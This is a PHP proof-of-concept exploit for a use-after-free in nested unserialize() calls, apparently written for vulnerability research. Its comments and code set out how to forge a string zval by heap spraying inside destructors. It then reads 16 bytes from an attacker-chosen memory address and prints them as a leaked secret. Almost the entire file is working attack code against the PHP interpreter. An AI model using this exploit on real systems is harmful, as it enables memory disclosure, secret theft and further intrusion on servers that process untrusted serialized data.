<?php
// 20518 arbitrary-read PoC
//
// Same UAF as reclaim: nested unserialize shares var_hash (via
// BG(unserialize).data level tracking), dangling arData pointer
// in var_entries after inner array is destroyed.
//
// arData layout (nTableSize=8, mixed HT):
//   Hash index: 64 bytes (before arData)
//   Bucket[0].val at allocation+64 (= arData+0)
//
// Forge IS_STRING (non-refcounted) with str = READ_TARGET_ADDR - 16.
// This puts:
//   str->gc  at target-16  (page data, zeros — readable)
//   str->h   at target-8   (page data, zeros — readable)
//   str->len at target+0   = secret[0..7] as uint64 (non-zero)
//   str->val at target+8   = secret[8..15] as string content
//
// Output: pack len bytes as LE uint64 || first 8 bytes of val → full secret.

error_reporting(0);
register_shutdown_function(function() { exit(0); });

$addr_str = getenv('READ_TARGET_ADDR');
if ($addr_str === false) exit(1);
$target = intval($addr_str, 16);

class X {
    public static int $x_count = 0;
    public static array $spray = [];
    public static bool $sprayed = false;

    public function __destruct() {
        self::$x_count++;
        if (self::$x_count > 128) return;
        @unserialize('a:1:{i:0;s:4:"AAAA";}');
        @unserialize('a:2:{i:0;O:5:"Probe":0:{};i:0;i:0;}');
    }
}

class Probe {
    public static int $p_count = 0;
    public static bool $leaked = false;

    public function __destruct() {
        self::$p_count++;
        if (self::$p_count > 55) return;
        if (self::$p_count <= 50) return;

        if (!X::$sprayed) {
            X::$sprayed = true;
            $target = $GLOBALS['target'];
            // str = target - 16: len overlaps secret[0..7], val overlaps secret[8..15]
            $str_ptr = $target - 16;
            $addr_bytes = pack("P", $str_ptr);

            $base = str_repeat("\x00", 295);

            // Bucket[0].val is at allocation+64 = content[40]
            // zval.value (str pointer) at content[40..47]
            for ($j = 0; $j < 8; $j++) {
                $base[40 + $j] = $addr_bytes[$j];
            }
            // zval.u1.type = IS_STRING (6) at content[48]
            $base[48] = "\x06";
            // zval.u1.type_flags = 0 (non-refcounted) at content[49]
            $base[49] = "\x00";

            for ($i = 0; $i < 8000; $i++) {
                $s = $base;
                $s[0] = chr($i & 0xff);
                $s[1] = chr(($i >> 8) & 0xff);
                X::$spray[] = $s;
            }
        }

        if (self::$leaked) return;

        foreach ([259, 261, 264, 266, 269, 271, 274, 276,
                  279, 281, 284, 286, 289, 291, 294, 296] as $r) {
            $result = @unserialize("a:1:{i:0;R:$r;}");
            if (!is_array($result) || !isset($result[0])) continue;
            $val = $result[0];
            if (!is_string($val)) continue;

            // len = *(uint64_t*)(target) = secret[0..7]
            $raw_len = strlen($val);
            // val[0..7] = bytes at target+8 = secret[8..15]
            $val_bytes = substr($val, 0, 8);
            if (strlen($val_bytes) < 8) continue;

            // Reconstruct the 16-byte secret:
            // bytes 0-7: len as LE uint64 = secret[0..7]
            // bytes 8-15: val[0..7] = secret[8..15]
            $len_bytes = pack("P", $raw_len);
            echo bin2hex($len_bytes . $val_bytes);
            self::$leaked = true;
            return;
        }
    }
}

$n = 128;
$payload = "a:" . ($n * 2) . ":{";
for ($i = 0; $i < $n; $i++) {
    $payload .= "i:$i;O:1:\"X\":0:{}";
    $payload .= "i:$i;i:0;";
}
$payload .= "}";

$r = @unserialize($payload);
